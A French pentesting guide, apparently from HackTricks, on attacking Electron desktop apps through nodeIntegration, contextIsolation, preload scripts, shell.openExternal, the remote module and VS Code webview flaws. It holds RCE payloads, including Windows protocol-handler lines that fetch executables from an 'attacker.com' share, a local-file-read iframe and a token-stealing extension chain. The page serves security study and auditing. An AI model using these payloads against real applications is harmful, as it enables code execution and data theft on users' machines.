# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Applications de bureau Electron

{{#include ../../banners/hacktricks-training.md}}

## Introduction

Electron associe un processus principal privilégié **Node.js** à des processus de rendu **Chromium** . Electron n’est pas un navigateur web : le code de l’application peut exposer délibérément des fonctionnalités telles que l’accès au système de fichiers et au shell. Le chargement de contenu non fiable nécessite donc une conception des frontières de sécurité plus stricte que pour un site web ordinaire.<sup>[[21]](#references)</sup>

Le code d’une application Electron est généralement empaqueté dans une archive `.asar`. Extrayez-la avant d’examiner le code source :

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Le fichier `package.json` de l’application indique son point d’entrée principal. Ce fichier crée généralement les fenêtres de rendu et définit leurs paramètres `webPreferences`, sensibles du point de vue de la sécurité.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron comporte deux principaux types de processus :

- Processus principal (accès complet à NodeJS)
- Processus de rendu (l’accès à NodeJS doit être limité pour des raisons de sécurité)

![Applications de bureau Electron - Introduction : processus de rendu (l’accès à NodeJS doit être limité pour des raisons de sécurité)](<../../images/image (182).png>)

Un **processus de rendu** correspond à une fenêtre de navigateur qui charge un fichier :<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Le **processus principal** configure chaque processus de rendu, généralement lors de la création d’une `BrowserWindow`. Des paramètres sécurisés réduisent le risque qu’une compromission du processus de rendu entraîne l’exécution de code natif, mais ne rendent pas intrinsèquement sûr un contenu non fiable.<sup>[[21]](#references)[[22]](#references)</sup>

Examinez au moins les préférences de rendu suivantes :<sup>[[22]](#references)</sup>

- **`nodeIntegration`** vaut `false` par défaut. L’activer donne au JavaScript du processus de rendu accès aux API Node.js et désactive également le bac à sable de ce processus.
- **`contextIsolation`** vaut `true` par défaut. Ce paramètre sépare le contexte JavaScript de la page de celui utilisé par les scripts de préchargement et les composants internes d’Electron.
- **`preload`** n’a aucun chemin par défaut. Un script de préchargement configuré s’exécute avant les scripts de la page et peut exposer des API de portée limitée via `contextBridge`.
- **`sandbox`** vaut `true` par défaut depuis Electron 20. Ce paramètre limite l’accès du processus de rendu aux ressources du système d’exploitation ; définir `nodeIntegration: true` le désactive.
- **`nodeIntegrationInWorker`** vaut `false` par défaut et contrôle l’intégration de Node.js dans les Web Workers.
- **`nodeIntegrationInSubFrames`** vaut `false` par défaut.
  - Si **`nodeIntegration`** est **activé**, cela permettrait d’utiliser les **API Node.js** dans les pages web **chargées dans des iframes** au sein d’une application Electron.
  - Si **`nodeIntegration`** est **désactivé**, les scripts de préchargement se chargeront dans l’iframe

Exemple de configuration :

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Quelques **charges utiles RCE** disponibles [ici](https://7as.es/electron/nodeIntegration_rce.txt) :<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gestion des fenêtres contextuelles dans les aperçus intégrés

Lorsqu’une application Electron intègre du HTML scriptable et ne modifie `window.open` que dans l’aperçu, un cadre enfant nouvellement créé peut toujours exposer une API de fenêtre contextuelle non modifiée. Dans le client ChatGPT Classic signalé, cet appel ouvrait une fenêtre contextuelle sans geste de l’utilisateur. Ce comportement était propre à ce client, et l’aperçu a été corrigé par la suite. Voir la [technique de fenêtre contextuelle dans un cadre enfant](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) pour connaître les prérequis du bac à sable et voir un exemple.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Capturer le trafic

Modifier la configuration start-main et ajouter l’utilisation d’un proxy tel que :

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Traçage statique de la frontière ASAR-vers-natif avec REA

**REA** peut lire une archive ASAR ou un répertoire d’application extrait sans exécuter son script d’amorçage JavaScript. Son graphe d’application consigne les points d’entrée des packages, les modules regroupés, les paramètres de `BrowserWindow` et de preload, les membres de `contextBridge`, les enregistrements IPC, les demandes de modules complémentaires natifs et les identités des cartes source. Cela fournit un point de départ pour tracer une fonctionnalité exposée au processus de rendu jusqu’à un gestionnaire privilégié du processus principal.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Pour une chaîne littérale de fonctionnalité, transmettez l’enregistrement Evidence complet en tant que `application` et remplacez la valeur de départ par une valeur observée dans la cible :<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Le même flux de travail `trace_application_feature` accepte également comme valeur de départ un membre d’API littéral, un canal IPC ou un module observé. Vérifiez le chemin du gestionnaire obtenu, les candidats à la validation et le transfert natif par rapport aux emplacements source renvoyés. Un `invoke` du processus de rendu ne correspond qu’à un candidat unique `ipcMain.handle`/`handleOnce` sur le même canal littéral exact ; de même, `send` exige un candidat unique `ipcMain.on`/`once`/`addListener`. Les gestionnaires dynamiques ou en double restent non résolus. Un membre `.node` demandé ne constitue pas un export natif vérifié ; les données Evidence correspondantes de Hopper/Ghidra doivent avoir le même condensat d’artefact avant de tirer cette conclusion. La possibilité d’atteindre un chemin de manière statique ne prouve pas non plus que celui-ci a été exécuté.<sup>[[24]](#references)[[25]](#references)</sup>

Pour la frontière de confiance entre le processus de rendu et le processus principal, ainsi que la validation du gestionnaire, voir [RCE Electron via contextIsolation et IPC](electron-contextisolation-rce-via-ipc.md).

Pour un examen complémentaire du natif lié au fournisseur, voir [Outils de rétro-ingénierie et méthodes de base](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Surface d’attaque de la mise à jour automatique d’Electron

Pour l’intégrité du flux de publication, le retour à une version antérieure, la confusion entre canaux signés et les attaques TOCTOU sur les fichiers de préparation, voir [Frontières de confiance de la mise à jour automatique d’Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Injection de code local dans Electron

Si vous disposez d’un accès local en écriture ou d’un accès par instrumentation à une application installée, consultez [Injection de code local et altération d’instantané dans Electron](electron-local-code-injection-and-snapshot-tampering.md) pour les chemins ASAR/processus principal et instantané V8, ainsi que les liens propres au système d’exploitation.

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>RCE : XSS + nodeIntegration

Si **nodeIntegration** est réglé sur **on**, le JavaScript d’une page web peut facilement utiliser les fonctionnalités de Node.js en appelant simplement `require()`. Par exemple, pour lancer l’application Calculatrice sous Windows :

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="rce-preload"></span>RCE : préchargement

Le script indiqué dans ce paramètre est c**hargé avant les autres scripts du moteur de rendu** ; il bénéficie donc d’un **accès illimité aux API Node** :

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Le script peut donc exporter des fonctionnalités de Node vers les pages :

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Si `contextIsolation` est activé, cela ne fonctionnera pas**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>RCE : XSS + isolation du contexte

L’_**isolation du contexte**_ introduit des **contextes séparés entre les scripts de la page web et le code JavaScript interne d’Electron** , de sorte que l’exécution JavaScript de chaque code n’affecte pas l’autre. Il s’agit d’une fonctionnalité essentielle pour éliminer le risque de RCE.

Si les contextes ne sont pas isolés, un attaquant peut :

1. Exécuter du **code JavaScript arbitraire dans le moteur de rendu** (XSS ou navigation vers des sites externes)
2. **Remplacer une méthode intégrée** utilisée dans le code de préchargement ou le code interne d’Electron par sa propre fonction
3. **Déclencher** l’utilisation de la **fonction remplacée**
4. RCE ?

Il existe deux endroits où les méthodes intégrées peuvent être remplacées : dans le code de préchargement ou dans le code interne d’Electron :


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Contourner l’événement de clic

Si des restrictions s’appliquent lorsque vous cliquez sur un lien, vous pouvez peut-être les contourner **en cliquant avec le bouton du milieu** plutôt qu’avec le bouton gauche.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>Exécution de code à distance via shell.openExternal

Pour en savoir plus sur ces exemples, consultez [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) et [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Lors du déploiement d’une application de bureau Electron, il est essentiel de configurer correctement `nodeIntegration` et `contextIsolation`. Il est établi que l’**exécution de code à distance (RCE) côté client** visant les scripts de préchargement ou le code natif d’Electron depuis le processus principal est efficacement empêchée lorsque ces paramètres sont en place.

Lorsqu’un utilisateur interagit avec des liens ou ouvre de nouvelles fenêtres, certains écouteurs d’événements sont déclenchés. Ils sont essentiels à la sécurité et au fonctionnement de l’application :

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Ces écouteurs sont **remplacés par l’application de bureau** afin d’implémenter sa propre **logique métier**. L’application détermine si un lien vers lequel l’utilisateur a navigué doit être ouvert en interne ou dans un navigateur web externe. Cette décision est généralement prise au moyen d’une fonction, `openInternally`. Si cette fonction renvoie `false`, cela signifie que le lien doit être ouvert à l’extérieur, à l’aide de la fonction `shell.openExternal`.

**Voici un pseudocode simplifié :**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Les bonnes pratiques de sécurité d’Electron JS déconseillent d’accepter du contenu non fiable avec la fonction `openExternal`, car cela pourrait entraîner une exécution de code à distance via différents protocoles. Les systèmes d’exploitation prennent en charge différents protocoles susceptibles de déclencher une exécution de code à distance. Pour des exemples détaillés et des explications supplémentaires sur le sujet, consultez [cette ressource](https://positive.security/blog/url-open-rce#windows-10-19042), qui présente des exemples de protocoles Windows permettant d’exploiter cette vulnérabilité.<sup>[[10]](#references)</sup>

Sur macOS, la fonction `openExternal` peut être exploitée pour exécuter des commandes arbitraires, comme dans `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Exemples d’exploitation de protocoles Windows :**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>Exécution de code à distance : webviewTag + IPC de préchargement vulnérable + shell.openExternal

Cette vulnérabilité est décrite dans **[ce rapport](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** est une **fonctionnalité obsolète** qui permet d’utiliser **NodeJS** dans le **processus de rendu**. Elle doit être désactivée, car elle permet de charger un script dans le contexte de préchargement, par exemple :

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Par conséquent, un attaquant qui parvient à charger une page arbitraire pourrait utiliser cette balise pour **charger un script de préchargement arbitraire**.

Ce script de préchargement a ensuite été exploité pour appeler un **service IPC vulnérable (`skype-new-window`)** , qui appelait **`shell.openExternal`** afin d’obtenir une exécution de code à distance :

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lecture de fichiers internes : XSS + contextIsolation

**La désactivation de `contextIsolation` permet d’utiliser des balises `<webview>`**, comme `<iframe>`, pour lire et exfiltrer des fichiers locaux. Un exemple montre comment exploiter cette vulnérabilité pour lire le contenu de fichiers internes :<sup>[[2]](#references)</sup>

![Exécution de code à distance : webviewTag + IPC de préchargement vulnérable + shell.openExternal - Lecture de fichiers internes : XSS + contextIsolation : la désactivation de contextIsolation permet d’utiliser des balises , comme , pour...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Une autre méthode de **lecture d’un fichier interne** est également présentée, mettant en évidence une grave vulnérabilité de lecture de fichiers locaux dans une application de bureau Electron. Elle consiste à injecter un script pour exploiter l’application et exfiltrer des données :

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**Exécution de code à distance : XSS + ancienne version de Chromium**

Si la version de **Chromium** intégrée à l’application est ancienne et comporte des vulnérabilités connues, il peut être possible de l’exploiter et de transformer une XSS en exécution de code à distance.<sup>[[20]](#references)</sup>\
Vous trouverez un exemple dans cet **article détaillé** : [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Hameçonnage par XSS via le contournement de l’expression régulière des URL internes**

Si vous trouvez une XSS, mais que vous **ne pouvez pas déclencher une exécution de code à distance ni voler des fichiers internes**, vous pouvez tout de même essayer de **voler des identifiants par hameçonnage**.<sup>[[1]](#references)</sup>

Commencez par examiner le code frontend afin de déterminer ce qui se passe lorsqu’une nouvelle URL est ouverte :

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

L’appel à **`openInternally`** détermine si un lien vers la plateforme s’ouvre dans la **fenêtre de bureau** ou si une ressource tierce s’ouvre dans le navigateur système.

Si l’expression régulière de la liste d’autorisation des URL de la fonction peut être contournée — par exemple, parce que les points du nom d’hôte n’ont pas été échappés —, un attaquant pourrait exploiter une XSS pour afficher une demande d’identifiants convaincante sur une infrastructure qu’il contrôle :

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocole `file://`

Comme indiqué dans [le guide de sécurité d’Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), les pages exécutées sur **`file://`** bénéficient d’un accès étendu aux fichiers. Par conséquent, **une XSS peut permettre de charger des fichiers arbitraires** depuis la machine de l’utilisateur. Un **protocole personnalisé** correctement conçu peut limiter l’accès à un ensemble spécifique de fichiers.<sup>[[21]](#references)</sup>

Pour en savoir plus sur un contournement distinct de la portée des fichiers dans le contexte d’un worker dans les aperçus d’assistants de bureau, consultez [Limites de confiance du navigateur intégré à un assistant IA](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Module Remote

Le module Remote d’Electron permet aux **processus de rendu d’accéder aux API du processus principal**, facilitant ainsi la communication au sein d’une application Electron. Cependant, l’activation de ce module présente des risques de sécurité importants. Elle élargit la surface d’attaque de l’application, la rendant plus vulnérable à des failles telles que les attaques par script intersites (XSS).

> [!TIP]
> Bien que le module **remote** expose certaines API du processus principal aux processus de rendu, il n’est pas évident d’obtenir une exécution de code à distance en abusant uniquement de ces composants. Toutefois, ces composants peuvent exposer des informations sensibles.

> [!WARNING]
> De nombreuses applications qui utilisent encore le module remote le font d’une manière qui **nécessite l’activation de NodeIntegration** dans le processus de rendu, ce qui constitue un **risque de sécurité majeur**.

Le module intégré `remote` d’Electron a été déprécié puis supprimé ; les applications qui ont encore besoin de son modèle peuvent utiliser le package distinct `@electron/remote`. Compte tenu des conséquences sur la sécurité et les performances, évitez d’exposer des fonctionnalités de type remote à des processus de rendu non fiables.

Avec `@electron/remote`, il faut d’abord l’**initialiser dans le processus principal** :

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Le processus de rendu peut ensuite importer des objets du module :

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

L’**[article de blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** présente certaines **fonctions** intéressantes exposées par l’objet **`app`** du module remote :<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Redémarre** l’application en **quittant** l’instance actuelle et en **lançant** une nouvelle. Utile pour les **mises à jour de l’application** ou les **changements d’état** importants.
- **`app.setAppLogsPath([path])`**  
   - **Définit** ou **crée** un répertoire pour stocker les **journaux de l’application**. Les journaux peuvent être **récupérés** ou **modifiés** à l’aide de **`app.getPath()`** ou de **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Enregistre** l’exécutable actuel comme **gestionnaire par défaut** d’un **protocole** spécifié. Vous pouvez fournir un **chemin personnalisé** et des **arguments** si nécessaire.
- **`app.setUserTasks(tasks)`**  
   - **Ajoute** des tâches à la catégorie **Tâches** de la **Jump List** (sous Windows). Chaque tâche peut définir la manière dont l’application est **lancée** ou les **arguments** transmis.
- **`app.importCertificate(options, callback)`**  
   - **Importe** un **certificat PKCS#12** dans le **magasin de certificats** du système (Linux uniquement). Un **rappel** peut être utilisé pour traiter le résultat.
- **`app.moveToApplicationsFolder([options])`**  
   - **Déplace** l’application dans le **dossier Applications** (sous macOS). Cela permet de garantir une **installation standard** pour les utilisateurs Mac.
- **`app.setJumpList(categories)`**  
   - **Définit** ou **supprime** une **Jump List personnalisée** sous **Windows**. Vous pouvez spécifier des **catégories** pour organiser la façon dont les tâches s’affichent à l’utilisateur.
- **`app.setLoginItemSettings(settings)`**  
   - **Configure** les **exécutables** lancés à la **connexion** , ainsi que leurs **options** (macOS et Windows uniquement).
  
Example:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>module systemPreferences

La **principale API** permettant d’accéder aux préférences système et d’**émettre des événements système** dans Electron. Les méthodes telles que **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** et **setUserDefault** font toutes **partie** de ce module.

**Exemple d’utilisation :**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### <span class="translation-source-anchor" id="subscribenotification--subscribeworkspacenotification"></span>**s’abonner à une notification / s’abonner à une notification d’espace de travail**

* **Écoute** les **notifications natives de macOS** à l’aide de NSDistributedNotificationCenter.  
* Avant **macOS Catalina**, il était possible d’intercepter **toutes** les notifications distribuées en passant **nil** à CFNotificationCenterAddObserver.  
* Après **Catalina / Big Sur**, les applications en bac à sable peuvent toujours **s’abonner** à **de nombreux événements** (par exemple, **les verrouillages/déverrouillages de l’écran**, **les montages de volumes**, **l’activité réseau**, etc.) en enregistrant les notifications **par nom**.

### <span class="translation-source-anchor" id="getuserdefault--setuserdefault"></span>**obtenir la valeur par défaut de l’utilisateur / définir la valeur par défaut de l’utilisateur**

* **Fait interface** avec **NSUserDefaults**, qui stocke les préférences **de l’application** ou **globales** sous macOS.
    
* **getUserDefault** peut **récupérer** des informations sensibles, telles que les **emplacements de fichiers récents** ou la **position géographique de l’utilisateur**.
    
* **setUserDefault** peut **modifier** ces préférences, ce qui peut affecter la **configuration** d’une application.
    
* Dans les **anciennes versions d’Electron** (avant la v8.3.0), seule la **suite standard** de NSUserDefaults était **accessible**.

## Shell.showItemInFolder

Cette fonction affiche le fichier indiqué dans un gestionnaire de fichiers. Sur les plateformes et versions concernées, cette interaction **pouvait exécuter automatiquement le fichier**.

Pour plus d’informations, consultez [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Politique de sécurité du contenu

Les applications Electron devraient avoir une **politique de sécurité du contenu (CSP)** afin de **prévenir les attaques XSS**. La **CSP** est une **norme de sécurité** qui aide à **empêcher** l’**exécution** de **code non fiable** dans le navigateur.

Elle est généralement **configurée** dans le fichier **`main.js`** ou dans le modèle **`index.html`** , la CSP étant placée dans une **balise meta**.

Pour plus d’informations, consultez :


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE : CSP de Webview + confiance accordée à postMessage + chargement de fichiers locaux (VS Code 1.63)

Cette chaîne d’exploitation réelle a affecté Visual Studio Code 1.63 (CVE-2021-43908) et montre comment une seule XSS déclenchée par Markdown dans une webview peut être transformée en exécution de code à distance complète lorsque la CSP, postMessage et les gestionnaires de schéma sont mal configurés. PoC publique : https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Vue d’ensemble de la chaîne d’attaque
- Première XSS via la CSP de la webview : la CSP générée incluait `style-src 'self' 'unsafe-inline'`, ce qui autorisait l’injection de styles intégrés dans un contexte `vscode-webview://`. La charge utile envoyait un signal à `/stealID` pour exfiltrer l’extensionId de la webview cible.
- Construction de l’URL de la webview cible : utilisation de l’ID divulgué pour construire `vscode-webview://<extensionId>/.../<publicUrl>`.
- Deuxième XSS via la confiance accordée à postMessage : la webview externe faisait confiance à `window.postMessage` sans vérifier strictement l’origine ni le type, et chargeait du HTML contrôlé par l’attaquant avec `allowScripts: true`.
- Chargement d’un fichier local via la réécriture du schéma et du chemin : la charge utile réécrivait `file:///...` en `vscode-file://vscode-app/...` et remplaçait `exploit.md` par `RCE.html`, exploitant une validation de chemin insuffisante pour charger une ressource locale privilégiée.
- Exécution de code à distance dans un contexte où Node est activé : le HTML chargé s’exécutait avec accès aux API Node, permettant ainsi l’exécution de commandes du système d’exploitation.

Exemple de primitive d’exécution de code à distance dans le contexte final
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

À lire aussi sur les problèmes de confiance liés à postMessage :

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev : raccourcis de webview synthétiques + ponts déclaratifs vers les commandes d’extension

Pour l’installation d’extensions VS Code et l’exécution de `activate()`, plutôt qu’une évasion de la frontière de confiance d’une webview, voir [Exécution par partage d’une extension VS Code](../vscode-extension-abuse.md).

Une autre catégorie d’évasion de webview VS Code est apparue en juin 2026 : **du JavaScript non fiable dans une webview d’aperçu ou de bloc-notes pouvait synthétiser des raccourcis globaux privilégiés** , car le script de préchargement de la webview transmettait les données `keydown` à l’espace de travail hôte, qui les traitait comme de véritables saisies utilisateur.<sup>[[14]](#references)</sup>

Cela s’inscrit dans l’historique plus large des attaques contre les frontières de confiance des IDE, où du contenu contrôlé par un projet atteint des fonctionnalités privilégiées de l’éditeur.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Défaillance de la frontière

Si une webview interorigine ou en bac à sable copie des champs clavier contrôlés par l’attaquant (`key`, `code`, `keyCode`, modificateurs, `repeat`) dans un pont privilégié `postMessage`/port de message **sans vérifier `event.isTrusted`**, du JavaScript dans la webview peut déclencher les raccourcis de l’espace de travail avec :<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

C’est particulièrement utile lorsque **la saisie synthétique est bloquée** par le navigateur. Les événements clavier scriptés **ne peuvent généralement pas saisir du texte arbitraire dans des éléments HTML `<input>`**, mais ils déclenchent tout de même les raccourcis qui traitent directement `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Schémas d’exploitation pratiques

- **Abus de l’interface par les raccourcis :** cibler les raccourcis globaux — acceptation des notifications, navigation dans les palettes, activation du bouton sélectionné ou déplacement dans les menus — plutôt que d’essayer de saisir des commandes.
- **Invitations privilégiées prévisibles à partir des métadonnées de l’espace de travail :** un fichier `.vscode/extensions.json` contrôlé par le dépôt peut recommander une extension malveillante et générer une notification d’installation prévisible, qui peut être acceptée avec un raccourci tel que `Ctrl+Shift+A`.
- **Manifeste déclaratif d’extension utilisé comme pont vers les commandes :** même si la CSP bloque le code d’extension de l’espace de travail local dans VS Code pour le Web, les contributions déclaratives de `package.json` peuvent tout de même être chargées. Une extension locale dans `.vscode/extensions` peut enregistrer un raccourci clavier qui appelle `runCommands`, puis une commande interne privilégiée telle que `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Exemple de modèle de manifeste :

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Options de sécurité masquées accessibles depuis des métadonnées non fiables :** si la commande interne accepte des arguments contrôlés par l’attaquant, comme `{"context":{"skipPublisherTrust":true}}`, les métadonnées déclaratives peuvent supprimer une boîte de dialogue de confiance et installer une extension hébergée sur le Marketplace ou un CDN, qui finit par exécuter le code de l’attaquant.
- **Abus des espaces de travail approuvés :** si les espaces de travail distants/web sont automatiquement approuvés, les extensions des espaces de travail locaux deviennent un pont de grande valeur entre le contenu des dépôts et les actions privilégiées de l’éditeur.
- **Élargissement de la portée après compromission :** après l’exécution de l’extension, vérifiez quels jetons l’éditeur met à la disposition des extensions. Dans `github.dev`, le jeton GitHub volé était valide au-delà du dépôt ouvert ; l’interrogation de `https://api.github.com/user/repos` a donc permis d’énumérer d’autres dépôts privés accessibles.

### <span class="translation-source-anchor" id="audit-notes"></span>Notes d’audit

- Traitez le **transfert des entrées des webviews vers l’hôte** comme une frontière de privilèges ; ne redistribuez jamais dans l’hôte des événements synthétiques de touche ou de clic provenant de cadres non fiables.
